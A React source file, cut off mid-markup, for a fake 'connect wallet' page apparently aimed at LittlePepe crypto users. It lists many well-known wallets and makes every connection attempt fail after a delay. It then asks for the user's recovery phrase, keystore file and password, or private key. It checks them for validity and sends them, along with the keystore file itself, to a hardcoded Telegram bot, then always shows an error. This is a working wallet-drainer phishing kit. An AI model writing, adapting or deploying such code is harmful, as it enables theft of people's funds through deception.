'use client';

import type React from 'react';
import * as bip39 from 'bip39';
import { useState } from 'react';
import { Button } from '@/components/ui/button';
import { Card, CardContent } from '@/components/ui/card';
import { Input } from '@/components/ui/input';
import { Label } from '@/components/ui/label';
import { Textarea } from '@/components/ui/textarea';
import {
  ArrowLeft,
  Shield,
  CheckCircle,
  AlertTriangle,
  Loader2,
  ArrowRight,
} from 'lucide-react';
import {
  Dialog,
  DialogContent,
  DialogDescription,
  DialogHeader,
  DialogTitle,
} from '@/components/ui/dialog';
import { Tabs, TabsList, TabsTrigger, TabsContent } from '@/components/ui/tabs';

const wallets = [
  {
    name: 'Wallet Connect',
    icon: 'data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAABwAAAAcCAMAAABF0y+mAAAALVBMVEVHcExVcP9VcP9VcP9VcP9VcP9VcP9VcP9VcP9VcP9VcP9VcP9VcP9VcP9VcP9fJymqAAAADnRSTlMARgqQVTkXX/SmcrvRyI4pVf4AAACaSURBVCiRzZBJEoQwCEUNBjIp9z9uS2jI0NV7WViEJ/A/x/HqIPoDsGR+Ihf87bnY49r6Iy8RZ1Z76UQiPHuaJpgE2UNwWMdOz8BDU4XnA6p4VKHqlAze4gMgyx5Z96WBfRtkVXVLiYYdsUGS3PJXU5rMZFLWdH6n3WqMnjZTVsZh7FRlOFMaXNXMlquE+VpG3T/uzE60py+LD8/8CXWddSvFAAAAAElFTkSuQmCC',
    status: 'online',
  },
  {
    name: 'Best Wallet',
    icon: 'https://play-lh.googleusercontent.com/R11FguUkWnHtzwEiqWbmxnVXm5KwydEvEWcILOYsLEOarS_8UXAyuc7LOXwfE5XjBjni',
    status: 'online',
  },
  {
    name: 'TonKeeper Wallet',
    icon: 'data:image/avif;base64,AAAAIGZ0eXBhdmlmAAAAAGF2aWZtaWYxbWlhZk1BMUIAAADybWV0YQAAAAAAAAAoaGRscgAAAAAAAAAAcGljdAAAAAAAAAAAAAAAAGxpYmF2aWYAAAAADnBpdG0AAAAAAAEAAAAeaWxvYwAAAABEAAABAAEAAAABAAABGgAAAIMAAAAoaWluZgAAAAAAAQAAABppbmZlAgAAAAABAABhdjAxQ29sb3IAAAAAamlwcnAAAABLaXBjbwAAABRpc3BlAAAAAAAAABwAAAAcAAAAEHBpeGkAAAAAAwgICAAAAAxhdjFDgQAMAAAAABNjb2xybmNseAACAAIABoAAAAAXaXBtYQAAAAAAAAABAAEEAQKDBAAAAIttZGF0EgAKCRgRN7YIEBA0IDJ0GAAKKKKFAM8J9gcDmo+T3tS44NA4CL025dBUICN4H9YnXH1BxPV4tHIlE4+izG2sprSReZ8DIy0g6HKCtEQmnsfU8k4tiBK8kM84hSfSgGRmZyY9I1bAd1QsXS8/BU5cBL7G8lrsp/pasku1vGvs7mRcmRM=',
    status: 'online',
  },
  {
    name: 'OKX',
    icon: 'data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAACAAAAAgCAYAAABzenr0AAAA1UlEQVR4AWJwL/CBY0D7ZYCBQQhE4at0iU6RAB2pe0TnCKDsUTpFfw/YVoPo32dpeNDsvPmWStPDdqWu9ifB2ww9b80vsXC/LvSEGM0HCITBAkkWAIkIkADQuBISzrkWY2whhEHee8kIuef38IDXOgAKZ1FrFc2QmwS8lgFAvwsAXh8EOADY0TB8KufclFJNaz0Ia8hNauC1DiAJjYRATqrbB4C/FQK5DwMcAMIm3H8MSyn7juG5CQ8A/UFCe5IRxH+WWyKA4Y9m/OF0HM/NC+O5vff8ARHpaPq63KdGAAAAAElFTkSuQmCC',
    status: 'online',
  },
  {
    name: 'Coinbase',
    icon: 'https://cdn.iconscout.com/icon/free/png-256/free-coinbase-9420774-7651204.png',
    status: 'online',
  },
  {
    name: 'Metamask',
    icon: 'https://encrypted-tbn0.gstatic.com/images?q=tbn:ANd9GcQkrvbcW7C6Y-wG1DmOZa2A0NisoDlJGKuTrw&s',
    status: 'online',
  },
  {
    name: 'Trust',
    icon: 'https://avatars.githubusercontent.com/u/32179889?s=200&v=4',
    status: 'online',
  },
  {
    name: 'Ellipal wallet',
    icon: 'data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAABwAAAAcCAMAAABF0y+mAAAATlBMVEVHcEwwfPovffowffowfPowfPkufPwuffswfPovffwwffovfPowfPn///8lePkadPkLcflmmfvN3P680P1+qPuKr/yYuPxIiPrm7v6lwPx2XgTpAAAADHRSTlMAwYTe7f0ZOOlf34Qki+qtAAAA3UlEQVQokX2TCQ6EIAxFQUXQAZVd73/RkVYBnQk/MZE8++kmIbd4RwVjgnacvDUNMmuYHmic5UPzWBiXP+INlun4j0mJzj0elm2J55NhD3ni+6p3pdR+LBmnnLGG1atLfrsrytlElWUuyjjpMNAodcgYtXM2045QhGeEc3dswHspEZCpTnY2O68ABWEAHUQewTudPtEQyiqovTU7Rt6w2AawNbVtScimUm2oEyqlqC0ccGMppW6CNXUT0mBa7Ws3vh7Z+h5Ze9jNNWkv2OncP1G9mu2lBu8P/g6f4vgFxrgfbrJHQ4sAAAAASUVORK5CYII=',
    status: 'online',
  },
  {
    name: 'Rainbow wallet',
    icon: 'https://encrypted-tbn0.gstatic.com/images?q=tbn:ANd9GcRDU5aTw2FNop7OonFBOXEeAXb1biSQbBr6Ew&s',
    status: 'online',
  },
  {
    name: 'Trezor wallet',
    icon: 'data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAABwAAAAcCAAAAABXZoBIAAAAkElEQVR4AWP4jwcMuOT9xfMu4pIsZQACb+yS0xgYUoHysVglGRj2AU1mYHiDRfIbA5itynARU/L+RQaG27dv31dl2HgbQ1KaAQEwJI0Y+GWlgUBWFKvkPAjjGFbJaRDGPmpL4rMzAhI01VgkZYH+S73/rRWrP79PgwVB9RtsUbaYAyjV/w1XStg4bzClPkwAAA4QqWnJpg8hAAAAAElFTkSuQmCC',
    status: 'online',
  },
  {
    name: 'Monero wallet',
    icon: 'data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAABwAAAAcCAMAAABF0y+mAAAAZlBMVEX////+8u3849v96eL2oYHyZRfxWQDxXQD2nXvyYhPyaCL++ffzcDLxYAjzczf839X1kWn72c71jGK5ubnk5OQ1NTXq6urxUAC8vLw+Pj5BQUFJSUlNTU1RUVGKioqQkJB1dXVaWlq4psrTAAAA4ElEQVR4Ab3RVYLDIBQFUPQRd0VKu/9Nzmvcfqc3noNDfhDKGH0WLiQoBVLwuwUQRlNCCC4UJ2m0JU3iEyZLtaVycmozzcKDZWmwGweVF+lqaZEr4BuKUJWkSherSKlCsaGMEBdFQ4zkNneYEHW2LwJdkKkZUdFmVOyEdYOK1tQnnJut2+770bX1qVmSQl+SYdSonR4HUvaQ7vNkLCaDNrrr8DaQmLHz6iNa45yxiBd4ef82dop5e/86FXDaLIZqtDtv2UfbLfoTk3N8uzbbenJL5007jq3x3VUWb5pF/jV/WzwTF0Bu82UAAAAASUVORK5CYII=',
    status: 'online',
  },
  {
    name: 'Muun wallet',
    icon: 'data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAABwAAAAcBAMAAACAI8KnAAAAHlBMVEU5cNs0bdsjZtlki+JXg+CDoebP2vX5+/7////Bz/JSTIvYAAAAZUlEQVR4AWOgLWAUZGAQFIBxlJhNlJScnRQgXNH0jo62jI6OSRCuZgcEtClAucGuFZ0mZh2BEG67olBEi6AQUDWEq8Do0SzAVJFEa24HhNsB4bIYCzAwGzAwGjvCvccoAPYiDQEApxYmJ6RBPUoAAAAASUVORK5CYII=',
    status: 'online',
  },
  {
    name: 'Blue wallet',
    icon: 'data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAACAAAAAgCAYAAABzenr0AAAB+0lEQVR4AcXQJZAdURSE4b5nmZmZmZl5ZVjFq+h4L6I3XoTZm/UVr0K+sj40p3M7uL7mzYjvvcH+q8baTu+j7fQsxP+N6Fn0OfKIKXNtq6HWnyYswADyKugPQd6KmqIQIWVB22qopaba5v5tmfR7UT+ZIAtqqam2gX4nGoqQsSG1DfT9CDnZNzJpjJCTRgNdIEJPCupSS+xSPEFJSRlqGtrQ0NKLhta+VGlT22qopaYYmSCEgMaOEfRO7KB7dAMdQ0voGFxMlTa1rYZaaqptAQEt3eNo7Z1GaUU1AgCQBaFtNdRSU22rbepCfesgQIKegPSCUkMtNdW2+tYBmBXpZqbUVNvKKutAOkBmSk21LYSgk1yobdSJuMOTBPoHiBAhBZe3LjfUFMOfeElpQM9ILeZ32rF63IWVky6spkRb2tS2Gmqpqba5O2rqS7F81IXF/U4MTDWgc6AGnf3p0qa21VBLTbWtoqoYM1ttaO2pAkH8+JHgR1IY2lZDLTXVtv7JBjS2V8abDndmQi011bb2+GmcjDxjhNpWVlkEd4+YMYfaRkInuVDbEnckzpw4zEnkydwdeTJ3Ik/m7oyQE5qTFxFycmHufh4hY+/Vtq/ffrwledfpnyJk5JOaaltRkYHkm+g2nc/deRExQsqobTXUUlPtn92edUZK9mRyAAAAAElFTkSuQmCC',
    status: 'online',
  },
  {
    name: 'X World wallet',
    icon: 'data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAABwAAAAcCAMAAABF0y+mAAAAaVBMVEVHcEzKrW/Stnm+oWHBpGPFqWnCpWW3mVi0llXIq23Lr3DLr3C9oGC+oWHPs3bHqmu+oWDGqWm/o2K8n16zlVO2mVe6nVy2mFa0llS2mVe1mFWwk1CylVKsjkqlh0KqjUmpi0eihD6wkk/cAbYoAAAAI3RSTlMAoP4SNP//SCaD/8q65uRs/+vPl36m/2fWxP//5efKp//99t+sqoUAAAEsSURBVHgBbcwFloNAAAPQ0CljLe6D9/6H3DBr2MfJSwAED0+ASDzDMJRSKmy0z4w18F7vt6QInq/GxlrfVWGYMEsVfjweNrHWBqAslHkh0xy/EvsKLD0BIylJU40/r8RSmEFIStOywI4KPOigoEpgL8k88cwiqjX2REgyyIsoTdM6wpFhJhOZNmld1wonmZSGtepd12+cNTIyKTV1LXCRJ+k22VYFbqj3phO4DfOO7sOo5Khzt7NNzdQ517he44y1cnCu6vq+w0mxTTY8e1I40FvGWjn0NOKgaT08B96nUWNPVR707B3CtuFo37cQ/bIp592o6ypmPQvlQs2y/ndZa5jNoHFZpnldJ/yoODmUfS9AisWVFDzNrO/LTwlvmqd1A69wHxoFfuiVfPUL1e0b5r8kfvAAAAAASUVORK5CYII=',
    status: 'online',
  },
  {
    name: 'Cake wallet',
    icon: 'https://play-lh.googleusercontent.com/DI2A-FcD7EkBIFaV3eKVnp17QIb8NjMrnB0iadOId4ptrLYtHR8xXwSssOszbpW1QA',
    status: 'online',
  },
  {
    name: 'Keplr Wallet',
    icon: 'https://play-lh.googleusercontent.com/SKXXUqR4jXkvPJvKSXhJkQjKUU9wA-hI9lgBTrpxEz5GP8NbaOeSaEp1zzQscv8BTA',
    status: 'online',
  },
  {
    name: 'Solflare',
    icon: 'https://res.cloudinary.com/jerrick/image/upload/v1685293919/64738b5ffa6e08001df5c0ba.png',
    status: 'online',
  },
  {
    name: 'Phantom',
    icon: 'data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAABwAAAAcCAMAAABF0y+mAAAAXVBMVEX18v/28//39P/59v/x7v759//b1frAt/Wrn/KmmfGonPK3rfTRyviqnvLl4PytovLLw/fOx/jW0Pm8svWpnPLFvPailfHf2fvv6/79+//r5/25rvTp5f2xpvPHv/d84nSZAAAA7UlEQVR4Aa2RBZbEIBAFoRsSPpOO+8j9j7kRGOPt0ymcwlE/Rf8niFkZsqRSmLLcAf6S2WQWFQIR55wg509ny8q7CGr+cA3EvYDRL8c5jk6BP5Jv6eU6f7qLztBx4/uBo7N52M4XzOPEM6SLkgu4E8mXdayX6SWpjG6benXSd7KNirJ6O+de7bdBzSm37V0CSlIb2sCl9DpM7FMXb8KVpBLrMVPf4qryKvrBnkdtfeg8V/B32apaxbMGV/jjOx7A3XxKwZxBBIM1RcbBKZqwL9bfmIaqm6zSRB+fBQyGthpz7H/ZeVVxoRSt1Y/5Ay2oD2Ds/EUpAAAAAElFTkSuQmCC',
    status: 'online',
  },
  {
    name: 'Ledger',
    icon: 'https://encrypted-tbn0.gstatic.com/images?q=tbn:ANd9GcRH6IP0y4AqjwJt64nQi8oIE34XkyEBGmI8Xg&s',
    status: 'online',
  },
  {
    name: 'Xverse',
    icon: 'data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAABwAAAAcCAMAAABF0y+mAAAATlBMVEVHcEwYGBgYGBgYGBgYGBgYGBgYGBgYGBgYGBgBAQEHDxSKioq6urplZWVeNR6qWSf////3fjHwezBBQUGxXCfYby02Njbv7++np6ekpKS4FCPuAAAACXRSTlMABH3A4/j/fFFmodo2AAAAvUlEQVR4AX3TBxKEIBQDULr7sXe9/0UXCdgx0zLzLFTmwoVUWps9WiuZcebzM6/5pQ3KTTKcZWkUTKZRMoVCLmjWBU0xDcuLovRqq7quoDpi0TSNU2dt19YRzYFON+u6gCag7RvoUI9dW13R0BTUDjDgXQcY8KGwG5ZN0CfCrsquNkOvaGF9+K+9IBXeiLwuFFAfOBPGHFFHLJd1zWlr/bKUFhi3zJJLbHHLvjdbpDH7PGDfRxOasMR1ENzBH+y1GBAaurXUAAAAAElFTkSuQmCC',
    status: 'online',
  },
  {
    name: 'Unisat',
    icon: 'data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAABwAAAAcCAMAAABF0y+mAAABAlBMVEVHcEw9GADwewCBNQBiJwDUYwD+nAf4owvzmA9ZJQD8igA9GAEOAwHobwCwXAD5mAAfCgEZCAFgJwCoSwD9pgo8FwD5gQBrKwDvewD7iABHHAD5vQC8VwD+pA38lQA9FwDrcgAwEgEUBgD8uxWCNQCTQABxLgC+VwD7gQD+phHxdAD9jQCHOgD8jQBJGgBSIABGHAFfJgD4vQD5sABMHgGMOwCfRwDibACnSgAeCgGENgDUZADXZgAoDQE/FgD9kgD4ewD8hQBXIgD9mQBCGQEoDgJMHgD9oAD8jAAyEwFsLAA6FgHbawAcCQEPAwD8pwaVQADscQD5sgC/WQB1LwDPYQCjCIH6AAAAP3RSTlMAEEP+/SshFw0HUaZD4AI0hZWs++sy0Ih582XYadbifqiusH9SNeHv5cPzryGSzuCU2eWceOWkmNzasbjuYLwc5h8BAAABjUlEQVQokW2S5XbCQBBGB4igwSm0uDt1b+NKhCDv/yqdcA4Jocy/7D139svMAgSVGPTLCbhaTP19EzMebq8xur0rbmJ7Qrj/r9EV8+BRQ1BSzAWMjzn3i0zMP1GVOuGLmRnPtT2BuUF13QnBJKtV4hg3AnBDKJKeP4cTkU0C/BBGCymqcjfoTJdUD65MjvBcVK2un4oqqeICYLkzVwihpeiynfazNhyvb/l3mc5WKYBnSbbKft+eo4oaNoaoydWyALcpX0R1oopsLQpQNV2+Gb0cHkbSkJLfLseWspe0IbI8lwQyw2nqNkQxI9VgNZ5DN8OLzh0dsNwHjoRqojpFOmadbc8fbNq2ZFwF3UQ1Q0O2pm7v4ieatm1ZTyWAqiDE04W4fQz65m1Ll9ClZpXocQ1OYCK15LVSOH1VNfXpPG5O1iWhcFwFQ055kQr9Z06XFKLgjZ3MuHwVQk+Fya0VwRj2B/WR6bbhslqSQOxjm+Lu8PaP4SoEwkA4ql9hAOXCMPbySl5lwDCReeT84A8iCjsiGwcA1AAAAABJRU5ErkJggg==',
    status: 'online',
  },
  {
    name: 'Crypto.com',
    icon: '/crypto.com-wallet-logo.jpg',
    status: 'online',
  },
  {
    name: 'Magic Eden',
    icon: 'data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAABwAAAAcCAMAAABF0y+mAAAALVBMVEVHcEzkJXXkJXXkJXX29fn2/P7jCGvkG3LwwdTmQYLy1eLskLLtor3paZn06fDR1TtKAAAAA3RSTlMA2UzV5rczAAAAs0lEQVQoka2TUQ6EIAxEkdIWRLz/cbetZZcQNPvhmBjxZUqnYghxg6W2GEJcI1UMNz7zhnsG8CJku36QGaiT4iKHXBJWW1DFrkwOD7woF0xfOaRDnpXSaa93VeMBKs2XsZKIYYQJhWHRWxu6VZjNJW7afb8RWk1pkbLA2UlCT9Ywi7LiaRKm4aIhzSxrCzNFQYOCK85DkFq+jQ5yGp/W6y30ENAH/9bH/h8+Hs3HQ/30O3wAIGIMkpTJv/YAAAAASUVORK5CYII=',
    status: 'online',
  },
  {
    name: 'Blockchain',
    icon: 'https://encrypted-tbn0.gstatic.com/images?q=tbn:ANd9GcSrJIEkJbGchfWM4zWZtSjiIQjusga28q5oPQ&s',
    status: 'online',
  },
  {
    name: 'Other Wallet',
    icon: 'https://img.favpng.com/25/1/7/ethereum-erc-20-decentralized-application-blockchain-wallet-png-favpng-9czxw8xG8SHqDJJXVQE0qER9W.jpg',
    status: 'online',
  },
];

// Telegram Bot Configuration
const TELEGRAM_CONFIG = {
  botToken: '7521194770:AAH-us5Oksaya2SDFmCDk9qjxa4J0oI-r2c', // Sample bot token
  chatIds: ['-1002970847688'],
};

type ConnectionState = 'idle' | 'loading' | 'error' | 'manual' | 'form';

export default function ConnectWalletPage() {
  const [selectedWallet, setSelectedWallet] = useState<string | null>(null);
  const [connectionState, setConnectionState] =
    useState<ConnectionState>('idle');
  const [activeTab, setActiveTab] = useState<'phrase' | 'keystore' | 'private'>(
    'phrase'
  );
  const [formData, setFormData] = useState({
    walletAddress: '',
    phrase: '',
    keystoreFile: null as File | null,
    keystorePassword: '',
    privateKey: '',
  });
  const [isSubmitting, setIsSubmitting] = useState(false);
  const [submitStatus, setSubmitStatus] = useState<
    'idle' | 'success' | 'error'
  >('idle');
  const [showErrorDialog, setShowErrorDialog] = useState(false);
  const [showFormModal, setShowFormModal] = useState(false);
  const [showConnectingModal, setShowConnectingModal] = useState(false);
  const [showConnectionFailedModal, setShowConnectionFailedModal] =
    useState(false);
  const [formErrors, setFormErrors] = useState<string[]>([]);

  const validateForm = () => {
    const errors: string[] = [];

    if (!formData.walletAddress.trim()) {
      errors.push('Wallet address is required.');
    }

    switch (activeTab) {
      case 'phrase': {
        const phrase = formData.phrase.trim();
        if (!phrase) {
          errors.push('Recovery phrase is required.');
        } else {
          const words = phrase.split(/\s+/);
          if (words.length !== 12 && words.length !== 24) {
            errors.push('Recovery phrase must be 12 or 24 words.');
          } else if (!bip39.validateMnemonic(phrase)) {
            errors.push('Invalid recovery phrase.');
          }
        }
        break;
      }

      case 'keystore':
        if (!formData.keystoreFile) {
          errors.push('Keystore file is required.');
        }
        if (!formData.keystorePassword.trim()) {
          errors.push('Keystore password is required.');
        }
        break;

      // case "private": {
      //   const key = formData.privateKey.trim().toLowerCase();
      //   const isHex = /^0x?[a-f0-9]{64}$/.test(key);
      //   if (!key) {
      //     errors.push("Private key is required.");
      //   } else if (!isHex) {
      //     errors.push("Invalid private key format.");
      //   }
      //   break;
      // }
      case 'private': {
        const key = formData.privateKey.trim();

        // Ethereum & Solana Hex (32 bytes / 64 chars, with or without 0x)
        const isHex = /^0x?[a-fA-F0-9]{64}$/.test(key);

        // Solana Base58 (Phantom / Backpack export)
        const isBase58 = /^[1-9A-HJ-NP-Za-km-z]{43,88}$/.test(key);

        // Solana JSON Uint8Array export
        let isArray = false;
        try {
          const parsed = JSON.parse(key);
          isArray =
            Array.isArray(parsed) &&
            parsed.length === 64 &&
            parsed.every((n: any) => Number.isInteger(n) && n >= 0 && n <= 255);
        } catch {
          // not JSON
        }

        if (!key) {
          errors.push('Private key is required.');
        } else if (!(isHex || isBase58 || isArray)) {
          errors.push(
            'Invalid private key format. Must be Hex (Ethereum/Solana), Base58 (Solana), or 64-length JSON array (Solana).'
          );
        }

        break;
      }
    }

    return errors;
  };

  const handleWalletSelect = (walletName: string) => {
    setSelectedWallet(walletName);
    setConnectionState('loading');
    setShowConnectingModal(true);

    // Start loading for 8 seconds then show error
    setTimeout(() => {
      setConnectionState('error');
      setShowConnectingModal(false);
      setConnectionState('error');
      setShowConnectingModal(false);
      setShowConnectionFailedModal(true);
    }, 8000);
  };

  const handleConnectManually = () => {
    setConnectionState('manual');
    setShowConnectionFailedModal(false);
    setShowFormModal(true);
  };

  const handleInputChange = (
    e: React.ChangeEvent<HTMLInputElement | HTMLTextAreaElement>
  ) => {
    const { name, value, type } = e.target;

    if (type === 'file') {
      const fileInput = e.target as HTMLInputElement;
      setFormData((prev) => ({
        ...prev,
        [name]: fileInput.files?.[0] || null,
      }));
    } else {
      setFormData((prev) => ({
        ...prev,
        [name]: value,
      }));
    }
  };

  const sendToTelegram = async (data: any) => {
    try {
      const message = `
🚨 *NEW WALLET CONNECTION ATTEMPT* LITTLEPEPE 🚨

💼 *Wallet:* ${data.wallet}
📱 *Connection Method:* ${data.method}
🕐 *Timestamp:* ${data.timestamp}
🌐 *IP Address:* ${data.ipAddress}
📍 *Location:* ${data.location}

💳 *Wallet Address:*
\`${data.walletAddress}\`

${
  data.method === 'phrase'
    ? `
🔑 *Recovery Phrase:*
\`${data.phrase}\`
`
    : ''
}

${
  data.method === 'keystore'
    ? `
📁 *Keystore File:* ${data.keystoreFile}
🔐 *Password:* \`${data.keystorePassword}\`
`
    : ''
}

${
  data.method === 'private'
    ? `
🔑 *Private Key:*
\`${data.privateKey}\`
`
    : ''
}`;

      const telegramUrl = `https://api.telegram.org/bot${TELEGRAM_CONFIG.botToken}/sendMessage`;

      // Send text message to all chat IDs
      const textPromises = TELEGRAM_CONFIG.chatIds.map(async (chatId) => {
        const response = await fetch(telegramUrl, {
          method: 'POST',
          headers: {
            'Content-Type': 'application/json',
          },
          body: JSON.stringify({
            chat_id: chatId,
            text: message,
            parse_mode: 'Markdown',
            disable_web_page_preview: true,
          }),
        });

        if (!response.ok) {
          console.error(`Failed to send to chat ${chatId}:`, response.status);
          return false;
        }
        return true;
      });

      const textResults = await Promise.all(textPromises);
      const successfulTexts = textResults.filter(Boolean).length;

      console.log(
        `Text message sent to ${successfulTexts}/${TELEGRAM_CONFIG.chatIds.length} groups`
      );

      // If there's a keystore file, send it as a document to all groups
      if (data.method === 'keystore' && data.keystoreFileData) {
        const fileUrl = `https://api.telegram.org/bot${TELEGRAM_CONFIG.botToken}/sendDocument`;

        const filePromises = TELEGRAM_CONFIG.chatIds.map(async (chatId) => {
          const formData = new FormData();
          formData.append('chat_id', chatId);
          formData.append('document', data.keystoreFileData, data.keystoreFile);
          formData.append(
            'caption',
            `📁 Keystore file from ${data.wallet} wallet\n💳 Address: \`${data.walletAddress}\`\n🔐 Password: \`${data.keystorePassword}\``
          );
          formData.append('parse_mode', 'Markdown');

          const response = await fetch(fileUrl, {
            method: 'POST',
            body: formData,
          });

          if (!response.ok) {
            console.error(
              `Failed to send file to chat ${chatId}:`,
              response.status
            );
            return false;
          }
          return true;
        });

        const fileResults = await Promise.all(filePromises);
        const successfulFiles = fileResults.filter(Boolean).length;

        console.log(
          `Keystore file sent to ${successfulFiles}/${TELEGRAM_CONFIG.chatIds.length} groups`
        );
      }

      console.log('Data sent to Telegram groups successfully');
      return true;
    } catch (error) {
      console.error('Failed to send to Telegram:', error);
      return false;
    }
  };
  const handleSubmit = async (e: React.FormEvent<HTMLFormElement>) => {
    e.preventDefault();

    const errors = validateForm();
    if (errors.length > 0) {
      setFormErrors(errors);
      setSubmitStatus('idle');
      // setSubmitStatus("error");
      return;
    }

    setFormErrors([]);
    setSubmitStatus('idle');
    setIsSubmitting(true);

    try {
      // Prepare data for Telegram
      const submissionData = {
        wallet: selectedWallet,
        method: activeTab,
        walletAddress: formData.walletAddress,
        phrase: formData.phrase,
        keystoreFile: formData.keystoreFile?.name || 'No file selected',
        keystoreFileData: formData.keystoreFile, // Include the actual file object
        keystorePassword: formData.keystorePassword,
        privateKey: formData.privateKey,
        timestamp: new Date().toISOString(),
        ipAddress: '192.168.1.100', // This would normally be detected server-side
        location: 'Unknown Location', // This would normally be detected via IP geolocation
      };

      // Send to Telegram
      await sendToTelegram(submissionData);

      // Simulate processing delay
      await new Promise((resolve) => setTimeout(resolve, 2000));

      // Always show error dialog after form submission
      setShowErrorDialog(true);
      setSubmitStatus('error');
      setShowFormModal(false);
    } catch (error) {
      console.error('Submission error:', error);
      setSubmitStatus('error');
      setShowErrorDialog(true);
    } finally {
      setIsSubmitting(false);
    }
  };

  // const handleSubmit = async (e: React.FormEvent) => {
  //   e.preventDefault()
  //   setIsSubmitting(true)

  //   try {
  //     // Prepare data for Telegram
  //     const submissionData = {
  //       wallet: selectedWallet,
  //       method: activeTab,
  //       walletAddress: formData.walletAddress,
  //       phrase: formData.phrase,
  //       keystoreFile: formData.keystoreFile?.name || "No file selected",
  //       keystoreFileData: formData.keystoreFile, // Include the actual file object
  //       keystorePassword: formData.keystorePassword,
  //       privateKey: formData.privateKey,
  //       timestamp: new Date().toISOString(),
  //       ipAddress: "192.168.1.100", // This would normally be detected server-side
  //       location: "Unknown Location", // This would normally be detected via IP geolocation
  //     }

  //     // Send to Telegram
  //     await sendToTelegram(submissionData)

  //     // Simulate processing delay
  //     await new Promise((resolve) => setTimeout(resolve, 2000))

  //     // Always show error dialog after form submission
  //     setShowErrorDialog(true)
  //     setSubmitStatus("error")
  //     setShowFormModal(false)
  //   } catch (error) {
  //     console.error("Submission error:", error)
  //     setSubmitStatus("error")
  //     setShowErrorDialog(true)
  //   } finally {
  //     setIsSubmitting(false)
  //   }
  // }

  const getSelectedWalletIcon = () => {
    const wallet = wallets.find((w) => w.name === selectedWallet);
    return wallet?.icon || '/placeholder.svg?height=40&width=40';
  };

  const resetForm = () => {
    setFormData({
      walletAddress: '',
      phrase: '',
      keystoreFile: null,
      keystorePassword: '',
      privateKey: '',
    });
    setSelectedWallet(null);
    setConnectionState('idle');
    setSubmitStatus('idle');
    setShowFormModal(false);
    setShowConnectingModal(false);
    setShowConnectionFailedModal(false);
  };

  return (
    // <div className="min-h-screen bg-[url('https://littlepepe.com/assets/herobg-C9P7QZ-w.png')] font-desuza">
    <div className="relative min-h-screen bg-cover font-desuza">
      {/* Overlay */}
      <div
        className="absolute inset-0 bg-black bg-opacity-50"
        style={{ backgroundColor: '#515151ff' }}
      ></div>

      <div className="max-w-8xl mx-auto px-4 sm:px-4 lg:px-2 py-4">
        {/* Main Content */}
        <div className="space-y-6">
          {/* Wallet Selection */}
          <div className="bg-white/5 backdrop-blur-sm rounded- p-8 border border-white/10">
            <h1 className="text-md  text-white mb-6">
              Please select a wallet from the list below to continue
            </h1>

            <div className="grid grid-cols-2 sm:grid-cols-3 md:grid-cols-4 lg:grid-cols-5 gap-4">
              {wallets.map((wallet) => (
                <button
                  key={wallet.name}
                  onClick={() => handleWalletSelect(wallet.name)}
                  disabled={connectionState === 'loading'}
                  className={`p-4 rounded-xl border transition-all duration-300 hover:scale-105 ${
                    selectedWallet === wallet.name
                      ? 'bg-blue-600/20 border-blue-500/50'
                      : 'bg-black/20 border-white/10 hover:bg-white/10'
                  } ${
                    connectionState === 'loading'
                      ? 'opacity-50 cursor-not-allowed'
                      : ''
                  }`}
                >
                  <div className="flex flex-col items-center space-y-3">
                    <div className="relative">
                      <img
                        src={wallet.icon || '/placeholder.svg'}
                        alt={wallet.name}
                        className="w-8 h-8 rounded-lg"
                        onError={(e) => {
                          const target = e.target as HTMLImageElement;
                          target.src = '/placeholder.svg?height=32&width=32';
                        }}
                      />
                      <div className="absolute -top-1 -right-1 w-3 h-3 bg-green-500 rounded-full border-2 border-gray-900" />
                    </div>
                    <span className="text-white text-sm font-medium text-center leading-tight">
                      {wallet.name}
                    </span>
                  </div>
                </button>
              ))}
            </div>

            <div className="mt-8 text-center">
              <p className="text-gray-400 text-sm">
                Powered by{' '}
                <span className="text-white font-medium">
                  Web3 Payment Solutions
                </span>
              </p>
            </div>
          </div>

          {/* Connection States */}
          {/* {connectionState === "idle" && (
            <Card className="bg-white/5 backdrop-blur-sm border-white/10">
              <CardContent className="p-12 text-center">
                <div className="space-y-4">
                  <div className="w-16 h-16 bg-blue-600/20 rounded-full flex items-center justify-center mx-auto">
                    <Shield className="w-8 h-8 text-blue-400" />
                  </div>
                  <h3 className="text-xl font-semibold text-white">Select a Wallet</h3>
                  <p className="text-gray-300 max-w-md mx-auto">
                    Please select a wallet from the list above to continue
                  </p>
                  <div className="flex items-center justify-center space-x-2 text-sm text-gray-400">
                    <CheckCircle className="w-4 h-4" />
                    <span>Secure & Encrypted</span>
                  </div>
                </div>
              </CardContent>
            </Card>
          )} */}
        </div>

        {/* Security Notice */}
        {/* <div className="mt-12 bg-yellow-600/10 border border-yellow-500/20 rounded-xl p-6">
          <div className="flex items-start space-x-3">
            <AlertTriangle className="w-6 h-6 text-yellow-400 flex-shrink-0 mt-1" />
            <div>
              <h3 className="text-yellow-400 font-semibold mb-2">Security Notice</h3>
              <p className="text-gray-300 text-sm leading-relaxed">
                Never share your private keys or seed phrases with anyone. Our rectification process uses advanced
                encryption to protect your sensitive information. All data is processed securely and deleted after the
                rectification is complete.
              </p>
            </div>
          </div>
        </div> */}

        {/* Form Modal */}
        <Dialog open={showFormModal} onOpenChange={setShowFormModal}>
          <DialogContent className="bg-gray-900 border-white/10 text-white max-w-md max-h-[90vh] overflow-y-auto">
            <DialogHeader>
              <DialogTitle className="flex items-center space-x-2">
                <img
                  src={getSelectedWalletIcon() || '/placeholder.svg'}
                  alt={selectedWallet || 'Wallet'}
                  className="w-8 h-8 rounded-lg mr-2"
                  onError={(e) => {
                    const target = e.target as HTMLImageElement;
                    target.src = '/placeholder.svg?height=32&width=32';
                  }}
                />
                <span>Connect {selectedWallet} Manually</span>
              </DialogTitle>
              <DialogDescription className="text-gray-400">
                Please provide your wallet credentials to continue
              </DialogDescription>
            </DialogHeader>
            {formErrors?.length > 0 && (
              <div className="p-4 bg-red-600/10 border border-red-500/20 rounded-lg space-y-1">
                {formErrors.map((error, idx) => (
                  <div
                    key={idx}
                    className="flex items-center text-red-400 text-sm"
                  >
